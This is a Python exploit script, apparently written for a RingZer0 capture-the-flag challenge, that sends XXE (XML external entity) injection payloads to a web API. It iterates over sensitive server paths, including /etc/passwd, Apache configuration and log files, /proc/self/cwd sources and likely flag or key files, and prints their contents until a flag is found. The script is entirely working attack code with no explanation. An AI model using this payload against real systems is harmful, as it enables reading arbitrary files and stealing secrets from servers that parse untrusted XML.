#!/usr/bin/env python3
import http.client
import re
from urllib.parse import urlencode, urlparse

BASE = "http://challenges.ringzer0ctf.com:10085/"

PATHS = [
    "/etc/passwd",
    "/etc/hosts",
    "/etc/apache2/sites-enabled/000-default.conf",
    "/etc/apache2/sites-available/000-default.conf",
    "/var/www/html/flag",
    "/var/www/html/flag.txt",
    "/var/www/flag",
    "/var/www/flag.txt",
    "/flag",
    "/flag.txt",
    "/home/flag",
    "/home/flag.txt",
    "/root/flag",
    "/root/flag.txt",
    "/var/www/html/.flag",
    "/var/www/html/facebook.txt",
    "/var/www/html/secret",
    "/var/www/html/secret.txt",
    "/var/www/html/key",
    "/var/www/html/key.txt",
    "/var/www/html/README",
    "/var/www/html/README.md",
    "/var/log/apache2/access.log",
    "/var/log/apache2/error.log",
    "/proc/self/cwd/flag",
    "/proc/self/cwd/flag.txt",
    "/proc/self/cwd/index.php",
    "/proc/self/cwd/api.php",
]


def read_path(path):
    xml = f'<!DOCTYPE x [<!ENTITY xxe SYSTEM "{path}">]><date>&xxe;</date>'
    p = urlparse(BASE)
    body = urlencode({"xml": xml})
    c = http.client.HTTPConnection(p.hostname, p.port, timeout=10)
    c.request("POST", "/api.php?xml", body=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
    r = c.getresponse()
    data = r.read().decode("utf-8", "replace")
    c.close()
    return data


def main():
    for path in PATHS:
        data = read_path(path)
        flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+", data)
        interesting = flags or data.strip()
        print(f"=== {path} len={len(data)} flags={flags} ===")
        if interesting:
            print(data[:3000])
        if flags:
            return


if __name__ == "__main__":
    main()
